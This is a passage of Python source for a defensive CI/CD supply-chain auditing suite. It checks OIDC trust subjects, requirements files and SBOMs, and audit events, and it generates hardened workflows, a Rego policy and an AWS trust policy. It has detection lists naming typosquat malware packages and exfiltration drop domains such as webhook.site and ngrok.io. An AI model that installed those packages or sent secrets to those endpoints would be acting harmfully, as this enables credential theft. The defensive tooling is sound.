                        f"The subject '{subject}' contains wildcards, untrusted PR contexts (e.g. pull_request), "
                        "or does not restrict to a protected branch or deployment environment."
                    ),
                    mitre_attack_id="T1098.001",
                    resource=sp_id,
                    remediation_guidance="Constrain subject to `repo:<org>/<repo>:ref:refs/heads/main` or `environment:production`.",
                    metadata={"subject": subject},
                )
            )

        risk_score = min(100.0, sum(30.0 for _ in findings))
        return OIDCAuditResult(
            provider_name="Azure Entra ID Workload Identity",
            role_arn_or_sp_id=sp_id,
            risk_score=risk_score,
            findings=findings,
            is_secure=len(findings) == 0,
            recommended_policy={
                "name": "GitHubActionsProductionCredential",
                "issuer": "https://token.actions.githubusercontent.com",
                "subject": "repo:<ORG>/<REPO>:ref:refs/heads/main",
                "description": "Hardened production federated credential",
                "audiences": ["api://AzureADTokenExchange"],
            },
        )


class DependencySecurityAuditor:
    """
    Audits dependency manifests and SBOM documents for supply chain threats:
    typosquatting, unpinned versions, and dependency confusion vectors.
    """

    KNOWN_MALICIOUS_PACKAGES = {
        "colourama",
        "python-nmap-lib",
        "reqeusts",
        "cryptography-v2",
        "azure-mgmt-compute-beta-mal",
        "flask-cors-extended",
        "discord-py-upgraded",
        "boto3-enhanced",
    }

    def audit_requirements_txt(
        self, content: str, manifest_name: str = "requirements.txt"
    ) -> DependencyAuditResult:
        """
        Parses python requirements.txt for unpinned packages, typosquat packages,
        and insecure extra-index-url definitions.
        """
        findings: List[SecurityFinding] = []
        vulnerable_packages: List[str] = []
        package_count = 0

        lines = content.splitlines()
        for idx, line in enumerate(lines, 1):
            line = line.strip()
            if not line or line.startswith("#"):
                continue

            # Check for insecure extra-index-url (Dependency Confusion attack surface)
            if line.startswith("--extra-index-url") or line.startswith("-i http://") or line.startswith("--index-url http://"):
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-DEP-INDEX-{hashlib.sha256(f'{manifest_name}:{idx}'.encode()).hexdigest()[:8]}",
                        title="Dependency Confusion Risk: Insecure or Extra Index URL",
                        category=DependencyThreatType.DEPENDENCY_CONFUSION_RISK.value,
                        severity=ThreatSeverity.HIGH,
                        description=(
                            f"Configuration `{line}` introduces dependency confusion vulnerability. "
                            "Pip searches both public PyPI and the secondary index concurrently. An attacker claiming "
                            "an internal package name on public PyPI can force arbitrary code execution during installation."
                        ),
                        mitre_attack_id="T1195.001",
                        resource=f"{manifest_name}:{idx}",
                        remediation_guidance=(
                            "Use a private repository proxy (such as Azure Artifacts or AWS CodeArtifact) with scoped "
                            "package namespaces and disable public fallbacks."
                        ),
                        metadata={"directive": line},
                    )
                )
                continue

            # Parse package spec
            pkg_match = re.match(r"^([a-zA-Z0-9_\-\.]+)(.*)", line)
            if pkg_match:
                package_count += 1
                pkg_name = pkg_match.group(1).lower()
                version_spec = pkg_match.group(2).strip()

                # 1. Check known malicious / typosquat package
                if pkg_name in self.KNOWN_MALICIOUS_PACKAGES:
                    vulnerable_packages.append(pkg_name)
                    findings.append(
                        SecurityFinding(
                            finding_id=f"FIND-DEP-MAL-{hashlib.sha256(f'{manifest_name}:{pkg_name}'.encode()).hexdigest()[:8]}",
                            title=f"Known Malicious Typosquat Package: {pkg_name}",
                            category=DependencyThreatType.KNOWN_MALICIOUS_PACKAGE.value,
                            severity=ThreatSeverity.CRITICAL,
                            description=(
                                f"Package '{pkg_name}' matches a known malicious dependency typosquat signature. "
                                "Adversaries publish typosquatted libraries containing hidden stealer malware or reverse shells."
                            ),
                            mitre_attack_id="T1195.002",
                            resource=f"{manifest_name}:{pkg_name}",
                            remediation_guidance=f"Remove '{pkg_name}' immediately and conduct forensic host review.",
                            metadata={"package": pkg_name},
                        )
                    )

                # 2. Check unpinned or floating versions
                if not version_spec or not re.match(r"^==[0-9a-zA-Z\.\-]+$", version_spec):
                    findings.append(
                        SecurityFinding(
                            finding_id=f"FIND-DEP-UNPIN-{hashlib.sha256(f'{manifest_name}:{pkg_name}'.encode()).hexdigest()[:8]}",
                            title=f"Unpinned Floating Dependency Version: {pkg_name}",
                            category=DependencyThreatType.UNPINNED_VERSION.value,
                            severity=ThreatSeverity.LOW,
                            description=(
                                f"Package '{pkg_name}' uses floating or unpinned version specifier '{version_spec or 'none'}'. "
                                "Future builds will silently pull newer releases, exposing the application to breaking changes or upstream compromises."
                            ),
                            mitre_attack_id="T1195.001",
                            resource=f"{manifest_name}:{pkg_name}",
                            remediation_guidance=f"Pin exact version with cryptographic hash: `{pkg_name}==1.0.0 --hash=sha256:...`.",
                            metadata={"package": pkg_name, "version_spec": version_spec},
                        )
                    )

        risk_score = 0.0
        for f in findings:
            if f.severity == ThreatSeverity.CRITICAL:
                risk_score += 40.0
            elif f.severity == ThreatSeverity.HIGH:
                risk_score += 25.0
            else:
                risk_score += 5.0

        return DependencyAuditResult(
            manifest_name=manifest_name,
            package_count=package_count,
            vulnerable_packages=vulnerable_packages,
            findings=findings,
            risk_score=min(100.0, risk_score),
        )

    def audit_cyclonedx_sbom(self, sbom_json: Dict[str, Any]) -> DependencyAuditResult:
        """
        Audits a CycloneDX SBOM JSON for missing cryptographic hashes,
        unverified repository endpoints, and malicious component names.
        """
        findings: List[SecurityFinding] = []
        vulnerable_packages: List[str] = []
        components = sbom_json.get("components", [])

        for comp in components:
            name = comp.get("name", "").lower()
            version = comp.get("version", "")
            hashes = comp.get("hashes", [])

            if name in self.KNOWN_MALICIOUS_PACKAGES:
                vulnerable_packages.append(name)
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-SBOM-MAL-{hashlib.sha256(name.encode()).hexdigest()[:8]}",
                        title=f"Malicious Component Flagged in CycloneDX SBOM: {name}",
                        category=DependencyThreatType.KNOWN_MALICIOUS_PACKAGE.value,
                        severity=ThreatSeverity.CRITICAL,
                        description=f"SBOM lists component '{name}' version '{version}' matching known threat intelligence signature.",
                        mitre_attack_id="T1195.002",
                        resource=name,
                        remediation_guidance="Purge component from build artifacts.",
                        metadata={"component": name, "version": version},
                    )
                )

            # Check if cryptographic hashes are missing from SBOM
            if not hashes:
                findings.append(
                    SecurityFinding(
                        finding_id=f"FIND-SBOM-NOHASH-{hashlib.sha256(name.encode()).hexdigest()[:8]}",
                        title=f"SBOM Component Missing Cryptographic Checksums: {name}",
                        category=DependencyThreatType.UNPINNED_VERSION.value,
                        severity=ThreatSeverity.LOW,
                        description=f"Component '{name}' does not contain cryptographic hashes (SHA-256) for artifact verification.",
                        mitre_attack_id="T1195",
                        resource=name,
                        remediation_guidance="Generate SBOM with cryptographic integrity hashes enabled.",
                        metadata={"component": name},
                    )
                )

        risk_score = min(100.0, sum(35.0 if f.severity == ThreatSeverity.CRITICAL else 10.0 for f in findings))
        return DependencyAuditResult(
            manifest_name="CycloneDX SBOM",
            package_count=len(components),
            vulnerable_packages=vulnerable_packages,
            findings=findings,
            risk_score=risk_score,
        )


class PipelineAuditEventAnalyzer:
    """
    Analyzes live CI/CD and audit logs (GitHub Audit Logs, Azure DevOps Events)
    to detect unauthorized runner registrations, secret exfiltration beacons,
    and branch protection tampering.
    """

    SUSPICIOUS_EXFILTRATION_DOMAINS = [
        "pastebin.com",
        "webhook.site",
        "ngrok.io",
        "requestcatcher.com",
        "pipedream.net",
        "canarytokens.com",
    ]

    def analyze_audit_event(self, event: Dict[str, Any]) -> List[SecurityFinding]:
        """
        Examines an audit event record for adversary tactics.
        """
        findings: List[SecurityFinding] = []
        action = event.get("action", "")
        actor = event.get("actor", "unknown")
        repo = event.get("repo", "unknown")

        # 1. Unauthorized self-hosted runner registration
        if action in ("org.register_self_hosted_runner", "repo.register_self_hosted_runner", "repo.create_runner_token"):
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-EVT-RUNNER-{hashlib.sha256(f'{action}:{actor}:{repo}'.encode()).hexdigest()[:8]}",
                    title="Suspicious Self-Hosted Runner Registration Event",
                    category=PipelineAnomalyType.UNAUTHORIZED_RUNNER_REGISTRATION.value,
                    severity=ThreatSeverity.HIGH,
                    description=(
                        f"Actor '{actor}' initiated action '{action}' on repository '{repo}'. "
                        "Unauthorized registration of self-hosted runners allows attackers to capture internal build jobs "
                        "and exfiltrate secrets passed during pipeline execution."
                    ),
                    mitre_attack_id="T1195.002",
                    resource=repo,
                    remediation_guidance="Verify actor identity and revoke unapproved runner tokens.",
                    metadata={"action": action, "actor": actor, "repo": repo},
                )
            )

        # 2. Branch protection tampering
        if action in ("protected_branch.destroy", "repo.bypass_pull_request_requirement", "protected_branch.update"):
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-EVT-BRANCH-{hashlib.sha256(f'{action}:{actor}:{repo}'.encode()).hexdigest()[:8]}",
                    title="Protected Branch Security Control Tampering",
                    category=PipelineAnomalyType.PROTECTED_BRANCH_BYPASS.value,
                    severity=ThreatSeverity.CRITICAL,
                    description=(
                        f"Actor '{actor}' modified or deleted protected branch enforcement ({action}) on '{repo}'. "
                        "Bypassing branch protection enables an adversary to push unreviewed malicious code directly to production."
                    ),
                    mitre_attack_id="T1562.001",
                    resource=repo,
                    remediation_guidance="Restore branch protection rules and enforce signed commits and required reviews.",
                    metadata={"action": action, "actor": actor},
                )
            )

        # 3. Network telemetry inspection: Secret exfiltration beacon
        dest_domain = event.get("destination_domain", "").lower()
        dest_ip = event.get("destination_ip", "")
        if any(d in dest_domain for d in self.SUSPICIOUS_EXFILTRATION_DOMAINS):
            findings.append(
                SecurityFinding(
                    finding_id=f"FIND-EVT-EXFIL-{hashlib.sha256(f'{repo}:{dest_domain}'.encode()).hexdigest()[:8]}",
                    title=f"CI Runner Outbound Network Exfiltration Beacon to {dest_domain}",
                    category=PipelineAnomalyType.SECRET_EXFILTRATION_BEACON.value,
                    severity=ThreatSeverity.CRITICAL,
                    description=(
                        f"A pipeline job executing in '{repo}' established an outbound connection to known exfiltration "
                        f"drop endpoint '{dest_domain}' ({dest_ip}). This is a high-confidence indicator of secret exfiltration."
                    ),
                    mitre_attack_id="T1048",
                    resource=repo,
                    remediation_guidance="Kill running workflow job, rotate all repository and organization secrets immediately.",
                    metadata={"destination_domain": dest_domain, "destination_ip": dest_ip},
                )
            )

        return findings


class PipelineGuardrailSynthesizer:
    """
    Synthesizes hardened security guardrails for CI/CD environments:
    - Hardened GitHub Actions workflow with commit SHA pinning & StepSecurity
    - Open Policy Agent (OPA) Rego policy for static workflow enforcement
    - Hardened AWS IAM OIDC Trust Policy JSON
    """

    @staticmethod
    def synthesize_hardened_workflow(
        workflow_name: str,
        build_commands: List[str],
        permissions: Optional[Dict[str, str]] = None,
    ) -> str:
        """
        Generates a hardened GitHub Actions workflow template meeting SLSA v1.0 Level 3 requirements.
        """
        perms = permissions or {"contents": "read"}
        perms_str = "\n".join(f"  {k}: {v}" for k, v in perms.items())
        commands_str = "\n".join(f"      - run: {cmd}" for cmd in build_commands)

        return f"""# Production Hardened CI/CD Workflow: {workflow_name}
# SLSA v1.0 Level 3 Aligned | Generated by Cloud Security Sentinel Suite

name: "{workflow_name}"

on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]

# Minimal Least-Privilege Top-Level Permissions Block
permissions:
{perms_str}

concurrency:
  group: ${{{{ github.workflow }}}}-${{{{ github.ref }}}}
  cancel-in-progress: true

jobs:
  secure-build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - name: Harden Runner Security
        uses: step-security/harden-runner@4d991eb9b905fa18b75a0950b44d52c451383437 # v2.11.0
        with:
          egress-policy: audit

      - name: Checkout Repository
        uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          persist-credentials: false

{commands_str}
"""

    @staticmethod
    def synthesize_opa_rego_policy() -> str:
        """
        Generates Open Policy Agent (OPA) Conftest Rego policy for pre-commit / PR CI gating.
        """
        return """package cicd.security

default allow = false

# Deny pull_request_target with head checkout
deny[msg] {
    input.on.pull_request_target
    some job in input.jobs
    some step in job.steps
    step.uses == "actions/checkout"
    contains(step["with"].ref, "head")
    msg := "CRITICAL: pull_request_target with head branch checkout detected (CWE-829 / SLSA L1 Violation)"
}

# Enforce commit SHA pinning for all external actions
deny[msg] {
    some job in input.jobs
    some step in job.steps
    step.uses
    not startswith(step.uses, "./")
    not startswith(step.uses, "docker://")
    parts := split(step.uses, "@")
    count(parts) == 2
    ref := parts[1]
    not regex.match("^[0-9a-fA-F]{40}$", ref)
    msg := sprintf("HIGH: Action '%v' must be pinned to immutable 40-character commit SHA", [step.uses])
}

# Enforce top-level permissions block
deny[msg] {
    not input.permissions
    msg := "MEDIUM: Workflow must explicitly define top-level least-privilege permissions block"
}

# Deny write-all permissions
deny[msg] {
    input.permissions == "write-all"
    msg := "HIGH: Workflow cannot request 'permissions: write-all'"
}
"""

    @staticmethod
    def synthesize_hardened_aws_oidc_trust_policy(
        github_org: str, repo: str, branch: str = "main", role_name: str = "GitHubActionsDeployRole"
    ) -> str:
        """
        Generates hardened AWS IAM Trust Policy enforcing strict OIDC subject and audience claims.
        """
        policy = {
            "Version": "2012-10-17",
            "Statement": [
                {
                    "Sid": "StrictGitHubOIDCFederation",
                    "Effect": "Allow",
                    "Principal": {
                        "Federated": "arn:aws:iam::<ACCOUNT_ID>:oidc-provider/token.actions.githubusercontent.com"
                    },
                    "Action": "sts:AssumeRoleWithWebIdentity",
                    "Condition": {
                        "StringEquals": {
                            "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
                            "token.actions.githubusercontent.com:sub": f"repo:{github_org}/{repo}:ref:refs/heads/{branch}",
                        }
                    },
                }
            ],
        }
        return json.dumps(policy, indent=2)


class SupplyChainDefenseSuite:
    """
    Unified facade orchestrating all supply chain security modules:
    workflow static analysis, OIDC trust validation, dependency auditing,
    and executive report compilation.
    """

    def __init__(self):
        self.workflow_analyzer = WorkflowSecurityAnalyzer()
        self.oidc_auditor = OIDCFederationAuditor()
        self.dependency_auditor = DependencySecurityAuditor()
        self.audit_analyzer = PipelineAuditEventAnalyzer()
        self.synthesizer = PipelineGuardrailSynthesizer()

    def generate_executive_report(
        self,
        workflow_results: List[WorkflowAuditResult],
        oidc_results: List[OIDCAuditResult],
        dependency_results: List[DependencyAuditResult],
    ) -> str:
        """
        Renders a comprehensive executive Markdown report.
        """
        total_findings: List[SecurityFinding] = []
        for w in workflow_results:
            total_findings.extend(w.findings)
        for o in oidc_results:
            total_findings.extend(o.findings)
        for d in dependency_results:
            total_findings.extend(d.findings)

        counts = {
            "CRITICAL": sum(1 for f in total_findings if f.severity == ThreatSeverity.CRITICAL),
            "HIGH": sum(1 for f in total_findings if f.severity == ThreatSeverity.HIGH),
            "MEDIUM": sum(1 for f in total_findings if f.severity == ThreatSeverity.MEDIUM),
            "LOW": sum(1 for f in total_findings if f.severity == ThreatSeverity.LOW),
        }

        # Calculate overall SLSA rating
        if counts["CRITICAL"] > 0:
            slsa_rating = "SLSA Level 0 (Non-Compliant - Critical Vulnerabilities)"
            ssdf_score = 42.5
        elif counts["HIGH"] > 0:
            slsa_rating = "SLSA Level 1 (Basic Automation with Gaps)"
            ssdf_score = 68.0
        elif counts["MEDIUM"] > 0:
            slsa_rating = "SLSA Level 2 (Hosted Build Service & Pinning)"
            ssdf_score = 85.0
        else:
            slsa_rating = "SLSA Level 3 (Fully Hardened Isolated Build Service)"
            ssdf_score = 98.0

        md = f"""# Supply Chain & CI/CD Pipeline Security Posture Report

**Generated:** {datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")}  
**Overall Posture:** {slsa_rating}  
**NIST SP 800-218 (SSDF) Alignment:** {ssdf_score}%  

---

## 1. Executive Summary

| Severity | Count | Status |
| :--- | :--- | :--- |
| **CRITICAL** | {counts['CRITICAL']} | {"⚠️ Action Required Immediately" if counts['CRITICAL'] > 0 else "✓ Clean"} |
| **HIGH** | {counts['HIGH']} | {"⚠️ Remediate in Sprint" if counts['HIGH'] > 0 else "✓ Clean"} |
| **MEDIUM** | {counts['MEDIUM']} | {"Notice" if counts['MEDIUM'] > 0 else "✓ Clean"} |
| **LOW** | {counts['LOW']} | Best Practice |
| **Total Findings** | **{len(total_findings)}** | |

---

## 2. Key Security Findings

"""
        if not total_findings:
            md += "✓ Zero security vulnerabilities detected across all scanned CI/CD workflows, OIDC trust policies, and dependency manifests.\n\n"
        else:
            for f in total_findings[:10]:
                md += f"### [{f.severity.value}] {f.title}\n"
                md += f"- **Resource:** `{f.resource}`\n"
                md += f"- **MITRE ATT&CK:** `{f.mitre_attack_id}`\n"
                md += f"- **Description:** {f.description}\n"
                md += f"- **Remediation:** {f.remediation_guidance}\n\n"

        md += """---

## 3. Defense-in-Depth Recommendations
1. **Enforce Commit SHA Pinning:** Convert all `uses: owner/action@tag` to immutable 40-character SHAs.
2. **Restrict Cloud OIDC Federation:** Pin AWS/Azure OIDC subjects to exact repository and branch (`ref:refs/heads/main`).
3. **Isolate Pull Requests:** Never combine `pull_request_target` with code checkout of external forks.
4. **Deploy StepSecurity Harden-Runner:** Block unauthorized outbound network beacons from CI runners.
"""
        return md
